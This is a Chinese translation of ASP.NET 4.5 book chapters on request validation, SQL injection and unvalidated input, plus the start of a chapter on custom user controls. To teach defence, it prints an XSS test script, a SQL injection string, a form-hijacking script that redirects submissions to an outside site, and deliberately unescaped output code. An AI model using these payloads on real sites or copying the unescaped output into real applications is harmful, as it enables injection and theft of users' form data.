![image](img/sq.jpg) **警告** 任何小于`4.0`的数字都会被解释为`2.0`设置，这会设置 ASP.NET 2 版本的验证模式。不应使用此设置——它会对请求应用急切验证，但仅针对那些目标为 Web Forms 的请求。这意味着如果你在自定义处理程序或模块中处理用户输入，你的应用程序将面临风险。`2.0`设置还允许你在`Page`指令中使用`ValidateRequest`属性来禁用 Web Forms 的验证，这通常不是一个好主意。如果你想要急切验证，请使用`4.0`设置。如果你想控制验证的应用方式，请使用我们将在本章后面描述的惰性验证功能。

你可以通过启动应用程序、请求`Valid.aspx` Web Form 并在其中一个`input`字段中输入任何有效的 HTML 元素来测试急切验证。我们喜欢使用`<script>alert("XSS")</script>`，因为它演示了一个简单的脚本攻击。点击`Submit`按钮，你将看到急切验证的效果，如图 30-4 所示。

![9781430242543_Fig30-04.jpg](img/9781430242543_Fig30-04.jpg)

图 30-4. 使用急切验证时提交危险输入的效果

ASP.NET 已经查看了随请求发送的所有表单数据，并检测到了`script`元素的开始标签（其中一项检查是查找`<`字符后跟字母，这是 HTML 元素的指示）。会抛出`HttpRequestValidationException`异常，导致图中显示的错误消息（但你不会想向用户显示这样的消息——有关如何管理错误的详细信息，请参见第 21 章）。验证检查在请求处理生命周期的早期执行，即使我们不在代码隐藏类中使用表单值，也会生成错误。

急切验证是一个很好的起点，特别是如果你刚接触 ASP.NET 编程。每个表单中的每个值都会被检查，你几乎不会遇到处理危险内容并使应用程序暴露于攻击的情况。

![image](img/sq.jpg) **提示** 并非所有被报告为危险的内容都实际上会成为问题。ASP.NET 框架只是根据数据包含的字符来查找*可能*有问题的数据。这主要意味着查找`<`和`>`字符以及 HTML 字符转义码。这种方法确实会产生误报，但谨慎行事总比冒险好。

### 使用惰性请求验证

有时急切验证会显得过度，例如当你只想处理大型表单中的少量值，或者当你需要访问未经验证的表单值时。在这些情况下，你可以使用*惰性验证*，它不会检查表单值中的危险内容，直到你尝试从`HttpRequest.Form`集合中获取该值。要启用惰性验证，我们需要更改`Web.config`文件中的`requestValidationMode`属性，如清单 30-17 所示。

***清单 30-17***. 在 Web.config 文件中启用惰性请求验证

```xml
<?xml version="1.0"?>
<configuration>
    <system.web>
      <compilation debug="true" targetFramework="4.5" />
      <httpRuntime targetFramework="4.5"requestValidationMode="4.5"  />
    </system.web>
</configuration>
```

惰性验证功能是在 ASP.NET 4.5 中引入的，这就是为什么我们必须在`Web.config`文件中将属性值设置为`4.5`。如果你现在启动应用程序并提交危险内容，你不会得到错误页面——这是因为验证过程仅在我们检索表单值时才会应用。你可以在清单 30-18 的`Valid.aspx.cs`代码隐藏文件中看到我们是如何做到这一点的。

***清单 30-18***. 在 Valid.aspx.cs 代码隐藏文件中检索表单值

```csharp
using System;
using System.Web;

namespace WorkingWithForms {
    public partial class Valid : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {
            if (Request.HttpMethod == "POST") {
                try {
                    nameResult.InnerText = Request.Form["name"];
                } catch (HttpRequestValidationException) {
                    nameResult.InnerText = "Dangerous data!";
                }
            }
        }
    }
}
```

![image](img/sq.jpg) **提示** 当`Web.config`文件未指定`requestValidationMode`属性时，惰性验证是默认行为。

当我们尝试从`HttpRequest.Form`集合中获取包含危险数据的表单值时，会抛出`HttpRequestValidationException`异常，因此我们使用`try...catch`块并通过显示简单消息而不是表单数据值来处理异常。表单数据的验证直到我们请求该值时才执行——即使在那时，也仅针对该单个值执行，而不是整个表单（因此称为*惰性*验证）。

### 关于 SQL 注入

SQL 注入发生在用户将 SQL 查询输入到输入字段中，试图让应用程序执行它时。ASP.NET 没有提供专门用于防止 SQL 注入的功能，但你可以采取一些基本步骤来最小化攻击风险。

第一种方法是不在应用程序中直接使用 SQL，这正是我们通过采用 Entity Framework 并通过存储库和模型对象处理数据所采取的方法。例如，在第 1 部分中构建的 SportsStore 应用程序中，我们根本没有使用 SQL 查询，但仍然能够对数据库执行所有标准操作。

如果你的应用程序必须直接使用 SQL，那么第二种方法是使用参数化查询。



这意味着你*不要*创建这样的查询：

```
string sql = "select * from users where name = " + userInput;
```

如果 `userInput` 变量的值来自表单元素，那么这种创建查询的方式就会存在问题。如果用户输入类似 `'joe' or '1'='1` 这样的值，他们将能够访问 `users` 表中的所有记录，因为你执行的查询将变成这样：

```
select * from users where name = 'joe' or '1' = 1
```

参数化查询会将用户输入插入到一个结构良好的查询中，不允许用户附加额外的限定条件，如下所示：

```
sqlCommand.CommandText = "select * from users where name = @name";
sqlCommand.Parameters.AddWithValue("name", userInput);
```

近年来，SQL 注入攻击已不那么普遍，但它们仍然是标准渗透工具包的一部分，你必须采取预防措施来保护你的应用程序。某些数据库和数据访问层内置了针对注入的保护，但你仍然应该避免简单地将用户输入追加到字符串中来创建查询。

### 使用未经验证的表单数据

使用惰性验证的好处之一是我们可以处理*未经验证的数据*，当我们需要能够接受来自用户的 HTML 片段时，这非常有用。我们使用 `HttpRequest.Unvalidated.Form` 集合来访问未经验证的表单数据，如清单 30-19 所示。

**清单 30-19.** 在 Valid.aspx.cs 文件中访问未经验证的表单数据

```
using System;
using System.Web;

namespace WorkingWithForms {
    public partial class Valid : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {
            if (Request.HttpMethod == "POST") {
                try {
                    nameResult.InnerText = Request.Form["name"];
                } catch (HttpRequestValidationException) {
                    nameResult.InnerText = "危险数据！";
                }
                htmlResult.InnerText = Request.Unvalidated.Form["html"];
            }
        }
    }
}
```

![image](img/sq.jpg) **警告** 在处理未经验证的数据时，你必须极其谨慎，因为你正在接受用户提供的任何值，而没有任何检查。请务必小心，并花时间尝试其他方法来实现应用程序所需的功能，而不是使用未经验证的数据。

ASP.NET 会验证请求的不同方面，包括标头、Cookie、查询字符串，以及本章最重要的表单数据。`HttpRequest.Unvalidated` 属性返回一个 `UnvalidatedRequestValues` 对象，该对象提供对请求中所有未经验证数据的访问，而不会触发验证过程。在表 30-2 中，我们列出了 `UnvalidatedRequestValues` 类定义的一组属性。

表 30-2. UnvalidatedRequestValues 类定义的属性

| 名称 | 描述 |
| --- | --- |
| `Cookies` | 返回随请求发送的 Cookie。 |
| `Form` | 返回未经验证的表单数据值的集合。 |
| `Headers` | 返回标头的集合。 |
| `Item` | 返回由 Cookie、查询字符串和表单值组成的集合，所有这些都未经验证。 |
| `Path` | 返回 URL 中的路径。 |
| `PathInfo` | 返回 URL 中的附加路径信息。 |
| `QueryString` | 返回查询字符串值的集合。 |
| `RawUrl` | 返回 URL 中主机名之后的部分。 |
| `Url` | 返回请求的 URL。 |

`UnvalidatedRequestValues` 属性返回的对象的工作方式与 `HttpRequest` 类中的对应对象相同，不同之处在于危险数据不会触发异常。

在清单中，我们使用了 `Form` 集合来获取为 `html` 字段输入的值，并将数据显示在 `id` 为 `htmlResult` 的 `span` 元素中。

你可以通过启动应用程序，请求 `Valid.aspx` Web 表单，并在 `Enter some HTML` 字段中输入 `My name is <b>Joe</b>` 来查看效果。当你提交数据时，你输入的 HTML 将显示出来而不会出现任何错误，如图 30-5 所示。

![9781430242543_Fig30-05.jpg](img/9781430242543_Fig30-05.jpg)

图 30-5. 显示未经验证的数据

图中的结果可能并非你所期望的那样——这是因为 ASP.NET 服务器端 HTML 控件会自动对其内容进行编码，以防止不安全的内容被浏览器解释为有效的 HTML。ASP.NET 非常热衷于阻止你处理危险数据——考虑到遭受攻击是多么容易，这是有充分理由的。

### 显示危险数据

如果你希望能够从用户那里获取 HTML 输入，*并且*让浏览器在响应中将其解释为 HTML，那么你需要使用代码块。在清单 30-20 中，你可以看到我们如何添加了一个代码块，将未经验证的表单值直接显示到 `Valid.aspx` Web 表单中。

**清单 30-20.** 在 Valid.aspx 文件中使用代码块显示危险数据

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Valid.aspx.cs" Inherits="WorkingWithForms.Valid" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
    <style>
        div { margin: 10px 0;}
        input { margin: 0 10px;}
    </style>
</head>
<body>
    <form id="form1" runat="server">
    <div>输入你的名字：<input name="name" /></div>
    <div>输入一些 HTML：<input name="html" /></div>
    <div><button type="submit">提交</button></div>
    <div>你输入的名字值是：<span id="nameResult" runat="server" /></div>
    <div>你输入的 HTML 是：<span id="htmlResult" runat="server" /></div>
    <div>你输入的 HTML 是：<%= Request.Unvalidated.Form["html"] %></div>
    </form>
</body>
</html>
```

你可以通过启动应用程序，请求 `Valid.aspx` Web 表单，并在 `input` 元素中输入相同的 HTML 片段来查看效果。代码块会将未经验证的表单值包含在响应中，该值将被解释为标准 HTML 元素，如图 30-6 所示。

![9781430242543_Fig30-06.jpg](img/9781430242543_Fig30-06.jpg)

图 30-6. 在 Web 表单响应中包含未经验证的数据

需要明确的是，这极其危险，仅仅因为你可以做某事，并不意味着你应该去做。显示危险内容，嗯，本身就是危险的。你可能希望用户输入像 `<b>` 这样的格式化标签，但这无异于将自己暴露在攻击之下。如果你想看看滥用这类应用程序是多么容易，请在 `input` 元素中输入以下 HTML 片段并提交表单：

```
<script src=" http://code.jquery.com/jquery-1.8.2.min.js">
</script><script>$(document).ready(function()   {$('form').attr("action", " http://apress.com").attr("method ", "get");});</script>
```

这个片段包含两个 `script` 元素。第一个从内容分发网络获取 jQuery 库。第二个 `script` 元素使用 jQuery 查找 `form` 元素，并更改 `action` 和 `method` 属性，以便下次提交时表单将通过 GET 请求发送到 `apress.com`。这是一个简单的例子，但它表明了避免显示未经验证和未编码的数据值是多么重要。



### 控件中的请求验证

使用延迟验证时，我们也可以通过 `ValidationRequestMode` 属性禁用单个控件的验证。为了演示，我们创建了一个名为 `ValidControls.aspx` 的 Web 表单，你可以在清单 30-21 中看到它。

**清单 30-21**. `ValidControls.aspx` 文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="ValidControls.aspx.cs" Inherits="WorkingWithForms.ValidControls" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <style>
        div { margin-bottom: 10px;}
    </style>
</head>
<body>
    <form id="form1" runat="server">
    <div>
        Enter your name:
        <asp:TextBox ID="name" runat="server" ValidateRequestMode="Disabled" />
    </div>
    <div>You entered: <%= name.Text %></div>
        <button type="submit">Submit</button>
    </form>
</body>
</html>
```

`ValidationRequestMode` 属性可应用于大多数控件，允许我们控制是否验证从用户处获取的输入。之所以说“大多数控件”，是因为它并非普遍可用或有用——例如，你不能将此属性用于服务器端 HTML 控件，但可以将其应用于不太可能显示用户内容的控件，例如功能丰富的 UI `Button` 控件。

![image](img/sq.jpg) **警告** 此技术与访问未经验证的表单数据同样危险。仅当你确信自己了解风险，并且已穷尽所有其他方法后，才应使用此技术。

在清单中，我们使用了 `TextBox` 控件，它是此测试的理想候选，因为它会生成一个 HTML `input` 元素。`ValidateRequestMode` 属性有三个值：`Inherit`、`Disabled` 和 `Enabled`。`Inherit` 是默认值，如果未应用该属性，则使用此值，这意味着验证设置将从父控件（如果控件位于层次结构的顶层，则从 `Page`）继承。`Disabled` 值（我们在示例中使用的值）会覆盖父控件设置并禁用验证。`Enabled` 属性会覆盖父控件设置并启用验证。

使用 `ValidateRequestMode` 属性时，务必通过控件属性获取用户输入。在清单中，我们通过 `Text` 属性获取用户输入到 input 元素中的数据，如下所示：

```
...
<div>You entered:<%= name.Text %></div>
...
```

控件会生成标准 HTML 元素，这意味着用户的数据将通过 `HttpRequest.Form` 集合获取——但 `ValidateRequestMode` 的效果仅应用于控件定义的属性（例如 `TextBox` 控件的 `Text`），尝试直接从表单集合中获取值将触发验证过程（如果用户提交了危险数据，则会触发异常）。

### 综合运用

为了结束本章，我们将重新讨论在单个 Web 表单中包含多个 `form` 元素的话题。我们之前的示例演示了功能丰富的 UI 控件和服务器端 HTML 元素的混合使用，但这并不是我们在自己项目中通常采用的方式，因为我们不太喜欢功能丰富的 UI 控件。相反，我们通常禁用视图状态功能，并创建包含服务器端 HTML 控件的多个表单。这会在两个表单之间创建对等性，意味着我们可以在代码隐藏类中以一致的方式处理它们。在清单 30-22 中，你可以看到我们如何修改 `MultiForm.aspx` Web 表单的内容以遵循此方法。

**清单 30-22**. 在 `MultiForm.aspx` 文件中创建两个对等的表单

```
<%@ Page Language="C#" AutoEventWireup="true" ViewStateMode="Disabled"
    CodeBehind="MultiForm.aspx.cs" Inherits="WorkingWithForms.MultiForm" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <style>
        div { margin-bottom: 10px;}
        label { width: 100px; display:inline-block}
        input[type=submit] {width: 120px;}
    </style>
</head>
<body>
    <div>
        <form method="post" action="MultiForm.aspx">
            <label>Enter a color:</label>
            <input id="color" value="Green" runat="server" />
            <button name="button" value="color">Submit Color</button>
        </form>
    </div>
    <div>
        <form method="post" action="MultiForm.aspx">
            <label>Enter a city:</label>
            <input id="city" value="London" runat="server" />
            <button name="button" value="city">Submit City</button>
        </form>
    </div>
    <div id="result" runat="server"></div>
</body>
</html>
```

此示例中的两个 `form` 元素都不是服务器端的，这意味着我们必须设置 `method` 和 `action` 属性值。我们移除了功能丰富的 UI 控件，并用 `input` 和 `button` 元素替换了它们。`input` 元素被设置为服务器端控件，以便我们可以在请求之间维护状态，但 `button` 元素只是标准 HTML。我们在 `button` 元素上使用了相同的 `name` 属性值，因为我们将两个表单都提交回同一个 Web 表单，并且需要能够确定哪个表单已被提交。在清单 30-23 中，你可以看到我们如何更新 `MultiForm.aspx.cs` 代码隐藏文件以支持这些更改。

**清单 30-23**. `MultiForm.aspx.cs` 代码隐藏文件的内容

```
using System;
using System.Web.UI;
using System.Web.UI.HtmlControls;

namespace WorkingWithForms
{
    public partial class MultiForm : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {
            if (Request.HttpMethod == "POST") {
                string name = Request.Form["button"];
                result.InnerText = string.Format("The {0} is {1}", name, GetValue(name));
            }
        }

        private string GetValue(string name) {
            string formValue = Request.Form[name];
            if (formValue != null) {
                Control c = FindControl(name);
                if (c is HtmlInputText) {
                    ((HtmlInputText)c).Value = formValue;
                }
            }
            return formValue;
        }
    }
}
```

我们能够简化处理表单的代码，因为我们知道它们的结构相同——这使我们能够在 `GetValue` 方法中轻松创建每个表单的有状态值，该方法使用表单字段的名称来设置已为响应实例化的服务器端 HTML 控件的值。

![image](img/sq.jpg) **提示** `HtmlInputText` 类用于表示服务器端文本 `input` 元素。我们将在第 33 章中更详细地描述此类。

请注意，我们是从 `HttpRequest.Form` 集合中获取用户的值，而不是从服务器端 HTML 控件的 `Value` 属性中获取；我们喜欢这样做，因为它可以更轻松地在已验证和未验证的输入值之间切换。在我们的应用程序中，我们很少使用未验证的数据（原因在本章中已列出），但我们确实发现，在追踪错误时，能够使用未验证的数据进行测试非常有用。

### 总结

在本章中，我们向你展示了 ASP.NET 如何使用 `form` 元素，以及如何验证请求以防止危险数据被引入应用程序并作为请求的一部分显示。我们向你展示了 ASP.NET 的多种方式。



### .NET 会尝试保护应用程序免受危险数据的侵害，但我们也向您展示了如何处理未经验证的数据——这需要极其谨慎。我们还介绍了关于 ASP.NET 最常见的误解之一：Web Forms 只能包含一个 `form` 元素。我们解释了限制在于只能有一个服务器端表单元素，这是因为视图状态被添加到响应中的方式所致。我们演示了在 Web Form 中使用多个 `form` 元素的不同方法，其中一种完全不依赖视图状态数据。在第 31 章中，我们将向您展示创建有效自定义控件所必需的关键技术。

## 第 31 章

![image](img/frontdot.jpg)

# 创建自定义控件

在本章中，我们将向您展示创建自定义控件所需的核心技术：如何创建和注册控件、如何管理控件使用的 ID、如何创建可通过声明性元素配置的控件，以及如何从服务器控件编写 HTML。

这些特性是所有 ASP.NET 控件的基础，理解它们将帮助您应用本书本部分后面介绍的内置控件，并且最重要的是，当您没有得到预期的行为时，帮助您弄清楚发生了什么。如果您只想开始将内置控件应用到项目中，可以跳过本章，等遇到问题再回来阅读。

### 准备示例项目

对于本章，我们使用 Visual Studio 的 `ASP.NET 空 Web 应用程序` 模板创建了一个名为 `Controls` 的新项目。我们添加了一个名为 `Default.aspx` 的 Web Form，其内容如清单 31-1 所示。

***清单 31-1***。Default.aspx.cs 文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true" 
    CodeBehind="Default.aspx.cs" Inherits="Controls.Default" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
    <style>
        input { width: 100px;}
        div { margin-bottom: 10px;}
    </style>
</head>
<body>
    <form id="form1" runat="server">
        <div>
            <input name="firstNumber" value="10" /> +
            <input name="secondNumber" value="31" />
            <button type="submit">=</button>
            <span id="result" runat="server"></span>
        </div>
    </form>
</body>
</html>
```

对于本章中的一些示例，我们将创建一个简单的计算器，您可以在 Web Form 中看到初始版本。这里有两个服务器端 `input` 元素和一个 `button`，该按钮在服务器端 `form` 元素中提交内容。我们将把这两个数据值视为整数，将它们相加，并使用服务器端 `span` 元素显示结果。您可以在清单 31-2 中看到我们如何执行计算，该清单显示了 `Default.aspx.cs` 代码隐藏文件的内容。

***清单 31-2***。Default.aspx.cs 文件的内容

```
using System;

namespace Controls {
    public partial class Default : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {
            if (Request.HttpMethod == "POST") {
                int firstVal = int.Parse(Request.Form["firstNumber"]);
                int secondVal = int.Parse(Request.Form["secondNumber"]);
                result.InnerText = (firstVal + secondVal).ToString();
            }
        }
    }
}
```

这是标准的 Web Form 功能，我们响应 `Load` 事件，检查是否正在处理 POST 请求，如果是，则使用 `HttpRequest.Form` 集合获取用户提交的值。我们将每个值解析为 `int`，将它们相加，并使用服务器端 `span` 元素显示结果。

您可以通过启动应用程序、在表单字段中输入值并单击按钮提交表单来测试 Web Form。结果显示在 `span` 元素中，如图 31-1 所示。该图显示了添加默认值的结果，我们使用 `Default.aspx` 文件中 `input` 元素的 `value` 属性设置了这些默认值。

![9781430242543_Fig31-01.jpg](img/9781430242543_Fig31-01.jpg)

图 31-1。测试 Default.aspx Web Form

![image](img/sq.jpg) **提示** 在第 34 章中，我们将向您展示如何验证表单 `input` 值，但在本章中，我们假设输入元素包含 `int` 值。

### 添加 jQuery

我们将在本章中使用一些基本的 jQuery。要将 jQuery 添加到项目中，请从 Visual Studio 的 `项目` 菜单中选择 `管理 NuGet 包`，在 `联机` 部分找到 jQuery，然后单击 `安装` 按钮下载并安装该包。（我们在第 4 章中提供了更详细的说明。）该包将在项目中创建一个 `Scripts` 文件夹，其中包含 jQuery 文件。我们目前不需要对 jQuery 做任何操作——我们将在本章后面使用它。

### 创建基本控件

我们将从创建一个控件开始，该控件重新实现 `Default.aspx` Web Form 中的计算器功能——我们将手动执行一些通常由控件自动处理的任务。我们这样做是为了让您了解一切在幕后是如何工作的，当自动功能无法按您期望的方式工作时，或者更常见的是，当您需要找出原因时，这一点非常宝贵。

我们将从一个*用户控件*开始，因为这是最容易使用的类型——正如我们在第 29 章中解释的那样，用户控件使用与 Web Forms 相同的声明性标记和代码隐藏文件组合，并允许我们快速构建自定义功能。

我们创建了一个名为 `Custom` 的文件夹，并使用 `Web 用户控件` 项目模板向其中添加了一个名为 `BasicCalc.ascx` 的新文件。`.ascx` 文件扩展名标识用户控件的声明性标记文件，其中包含 `Control` 指令。在清单 31-3 中，您可以看到 `Custom/BasicCalc.ascx` 文件的初始版本，我们将把它用作一个简单的占位符，同时介绍一些基本的控件功能以及注册控件以在 Web Forms 中使用的过程。

***清单 31-3***。BasicCalc.ascx 文件的初始版本

```
<%@ Control Language="C#" AutoEventWireup="true" 
    CodeBehind="BasicCalc.ascx.cs" Inherits="Controls.Custom.BasicCalc" %>

这是 BasicCalc 控件
```

#### 理解 Control 指令

`.ascx` 文件包含 `Control` 指令，该指令类似于 Web Forms 中使用的 `Page` 指令，并在第 12 章中进行了描述。`Control` 指令定义了表 31-1 中描述的属性，其中许多属性与 `Page` 指令定义的属性类似。（我们从表中省略了一些属性，因为它们不常用或支持旧版功能。）

表 31-1。Control 指令定义的属性

| 名称 | 描述 |
| --- | --- |
| `AutoEventWireup` | 当设置为 `true` 时，自动将处理程序方法与其名称中指定的事件关联。请注意，控件事件处理程序方法以 `Page_` 为前缀。要处理 `Load` 事件，您需要指定一个名为 `Page_Load` 的方法，就像在 Web Form 中一样。 |
| `ClientIDMode` | 指定用于为控件创建 ID 的策略；有关详细信息，请参阅“理解控件 ID”部分。 |



| | `CodeBehind` | 指定用户控件的代码隐藏文件。 | | `EnableViewState` | 指定控件的视图状态配置；详见第 32 章。 | | `Inherits` | 指定控件的基类，通常是代码隐藏类中定义的类。对于用户控件，基类应派生自`System.Web.UI.UserControl`。 | | `Language` | 指定用于代码块的.NET 编程语言。本书始终使用 C#，但你可以使用任何.NET 语言。 |

列表中的`Control`指令是 Visual Studio 为新建用户控件自动生成的。它指定代码块将使用 C#编写，将`BasicCalc.ascx.cs`标识为代码隐藏文件，并将`Controls.Custom.BasicCalc`类设置为控件的基类。`Controls.Custom.BasicCalc`类如清单 31-4 所示。

***清单 31-4***。Custom/Basic.ascx.cs 代码隐藏类的内容

```
using System;

namespace Controls.Custom {
    public partial class BasicCalc : System.Web.UI.UserControl {
        protected void Page_Load(object sender, EventArgs e) {

        }
    }
}
```

该清单展示了 Visual Studio 创建的默认类。`UserControl`类是最常用的基类，尽管我们将在后续章节中遇到其他替代方案。控件的代码隐藏类与 Web 窗体的代码隐藏类相似，因为`UserControl`和`Page`都派生自`System.Web.UI.Control`类，该类为大多数 Web 窗体组件提供了通用功能。这就是为什么控件中自动连接的事件处理程序方法以`Page_`为前缀，并且你可以通过相同的属性（`ApplicationInstance`、`Context`、`Request`、`Response`）访问相同的上下文对象（`HttpApplication`、`HttpContext`、`HttpRequest`、`HttpResponse`）。我们将在后续章节中结合上下文解释不同的控件类。

### 注册和应用控件

我们将在添加功能之前注册控件，以便在应用更改时看到效果。注册控件有两种方式——在 Web 窗体中使用`Register`指令，或使用`Web.config`文件。以下部分将展示这两种方法。

![image](img/sq.jpg) **提示** 你无需注册内置的 ASP.NET 控件。这些控件已在配置文件层次结构中配置，如第 27 章所述。你只需要注册自己创建的控件。

#### 使用 Register 指令

当你希望仅在单个 Web 窗体中使用控件时，可以使用该指令。在清单 31-5 中，你可以看到我们如何应用`Register`指令将`BasicCalc`控件添加到`Default.aspx` Web 窗体中。

***清单 31-5***。在 Default.aspx 文件中使用 Register 指令

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Default.aspx.cs" Inherits="Controls.Default" %>

<%@ Register TagPrefix="CC" TagName="Calc" Src="∼/Custom/BasicCalc.ascx" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
    <style>
        input { width: 100px;}
        div { margin-bottom: 10px;}
    </style>
</head>
<body>
    <form id="form1" runat="server">
        <div>
            <input name="firstNumber" value="10" /> +
            <input name="secondNumber" value="31" />
            <button type="submit">=</button>
            <span id="result" runat="server"></span>
        </div>
        <div>
            <CC:Calc id="Calc" runat="server" />
        </div>
    </form>
</body>
</html>
```

当与用户控件一起使用时，`Register`指令定义了表 31-2 中所示的属性。（服务器控件使用另一组不同的属性，本章后面会介绍。）

表 31-2。应用于用户控件时 Register 指令定义的属性

| 名称 | 描述 |
| --- | --- |
| `TagPrefix` | 指定用于组织控件的前缀。内置控件的标签前缀为`asp`。对于小型项目，我们倾向于使用前缀`CC`，表示*自定义控件*。对于大型项目，我们倾向于使用代表控件来源的前缀，通常是开发维护该功能的团队或组织部门。 |
| `TagName` | 指定控件在 Web 窗体中使用的名称。 |
| `Src` | 指定包含用户控件标记的`.ascx`文件。 |

根据该表，你可以看到我们使用标签前缀`CC`和标签名称`Calc`注册了控件。我们将`Src`属性设置为`Custom/BasicCalc.ascx`文件，该文件包含用户控件的标记，并且必须使用我们在第 22 章中介绍的波浪号（`∼`）表示法来指定。

#### 应用控件

当我们在 Web 窗体标记中声明控件实例时，需要组合使用标签前缀和名称，如下所示：

```
... <CC:Calc runat="server" /> ...
```

请注意，即使此声明与标准 HTML 元素毫无混淆之处，我们仍然必须应用`runat`属性。注册并应用控件的结果是，它生成的 HTML 片段会包含在 Web 窗体生成的响应中，如图 31-2 所示。

![9781430242543_Fig31-02.jpg](img/9781430242543_Fig31-02.jpg)

图 31-2。将用户控件添加到 Web 窗体

我们在`Custom/BasicCalc.ascx`文件中定义的占位符文本被添加到了`Default.aspx` Web 窗体生成的输出中。

#### 在 Web.config 文件中注册控件

`Register`指令的替代方案是使用`Web.config`文件，其效果是在整个应用程序中设置该控件。这比在多个位置重复相同的`Register`指令更有用，但当控件及其使用的 Web 窗体定义在同一个目录中时，此方法无法使用。我们希望在`Default.aspx` Web 窗体中使用`BasicCalc`控件，这就是为什么我们在示例项目中添加了`Custom`文件夹。你可以在清单 31-6 中看到如何在`Web.config`文件中注册控件。

***清单 31-6***。在 Web.config 文件中注册用户控件

```
<?xml version="1.0"?>

<configuration>
    <system.web>
      <compilation debug="true" targetFramework="4.5" />
      <httpRuntime targetFramework="4.5" />

      <pages>
        <controls>
          <add tagPrefix="CC" tagName="Calc" src="∼/Custom/BasicCalc.ascx"/>
        </controls>
      </pages>

    </system.web>
</configuration>
```

`system.web/pages/controls`元素是一个集合配置节，用于管理应用程序中注册的控件集。`add`元素定义了与`Register`指令相同的属性，如表 31-2 所述。对于已在`Web.config`文件中配置的控件，你无需使用`Register`指令，这使我们能够从`Default.aspx`文件中移除该指令，如清单 31-7 所示。如清单所示，我们仍然以相同的方式*应用*控件。

***清单 31-7***。在 Default.aspx 文件中使用已在 Web.config 文件中注册的控件

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Default.aspx.cs" Inherits="Controls.Default" %>
```



```html
<!DOCTYPE html>
<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <style>
        input { width: 100px; }
        div { margin-bottom: 10px; }
    </style>
</head>
<body>
    <form id="form1" runat="server">
        <div>
            <input name="firstNumber" value="10" /> +
            <input name="secondNumber" value="31" />
            <button type="submit">=</button>
            <span id="result" runat="server"></span>
        </div>
        <div>
            <CC:Calc id="Calc" runat="server" />
        </div>
    </form>
</body>
</html>
```

我们倾向于使用 `Web.config` 文件，因为它提供了一个统一的位置来注册所有自定义控件，这使得在整个应用程序中应用更改更加容易，而无需追踪并修改多个 `Register` 指令。

### 为控件添加功能

我们已经创建了一个控件，注册了它，并将其添加到 `Default.aspx` Web 窗体中。现在我们可以开始添加功能了。我们将重新创建本章开头定义的计算器功能，但这次我们将手动实现，避免使用服务器端 HTML 元素和其他内置控件。用户控件的吸引力之一在于，它们允许你通过组合其他控件来快速构建功能，但我们希望访问一些底层的 ASP.NET 功能，以便你能了解一些重要的控件特性在幕后是如何工作的。

我们在 `Custom/BasicCalc.ascx` 文件中用一些基本的 HTML 元素补充了占位符消息，如清单 31-8 所示，以便用户能够提供数值并提交表单。

***清单 31-8***。向 `Custom/BasicCalc.ascx` 文件添加 HTML 元素

```
<%@ Control Language="C#" AutoEventWireup="true"
    CodeBehind="BasicCalc.ascx.cs" Inherits="Controls.Custom.BasicCalc" %>

这是 BasicCalc 控件

<div>
    <input name="<%= GetId("firstNumber") %>" value="10"  /> +
    <input name="<%= GetId("secondNumber") %>" value="31" />
    <button type="submit">=</button>
    <span id="result" runat="server"></span>
</div>
```

这些元素与我们之前在 `Default.aspx` Web 窗体中使用的元素类似，但我们通过一个名为 `GetId` 的代码隐藏方法设置了 `name` 属性的值。正如我们在第 29 章中解释的，控件生成的元素会包含在应用它们的 Web 窗体的 `form` 数据中，这意味着我们必须确保创建唯一的 `name` 属性值，以免控件干扰 Web 窗体或其他控件中的元素——这正是我们的 `GetId` 方法所负责的。你可以在清单 31-9 中看到我们是如何实现这个方法的，该清单展示了 `BasicCalc.ascx.cs` 代码隐藏类。

***清单 31-9***。`BasicCalc.ascx.cs` 代码隐藏类的内容

```
using System;

namespace Controls.Custom {
    public partial class BasicCalc : System.Web.UI.UserControl {

        protected void Page_Load(object sender, EventArgs e) {
            if (Request.HttpMethod == "POST") {
                int firstVal = int.Parse(GetFormValue("firstNumber"));
                int secondVal = int.Parse(GetFormValue("secondNumber"));
                result.InnerText = (firstVal + secondVal).ToString();
            }
        }

        protected string GetFormValue(string name) {
            return Request.Form[GetId(name)];
        }

        protected string GetId(string name) {
            return string.Format("{0}{1}{2}", ClientID, ClientIDSeparator, name);
        }
    }
}
```

![image](img/sq.jpg)

**提示** 如果你不确保元素具有唯一的 `id` 和 `name` 属性，就会面临*表单值冲突*的风险，即两个组件在 `input` 元素中使用了相同的属性值。当用户提交表单时，这个问题就会显现出来，具体行为取决于所使用的浏览器。有些浏览器会发送第一个具有重复属性的 `input` 元素的值，而其他浏览器则会发送用逗号分隔的多个值。不要试图通过预测这种行为来避免创建唯一的属性值；当新版本的浏览器采用不同的行为时，你只会引发问题。

`Control` 类（所有控件的最终基类）提供了两个属性，我们可以用它们为控件生成的元素创建唯一的属性值：`ClientID` 和 `ClientIdSeparator`。我们使用这些属性来创建包含控件层次结构详细信息的 `name` 属性值；这种技术确保我们能够使用 `input` 元素，而不会干扰其他控件或 Web 窗体本身。你可以通过启动应用程序，请求 `Default.aspx` Web 窗体，并查看发送到浏览器的 HTML 来观察效果。`BasicCalc` 控件生成的 `input` 元素如下所示：

```
<input name="Calc_firstNumber" value="10"  /> +
<input name="Calc_secondNumber" value="31" />
```

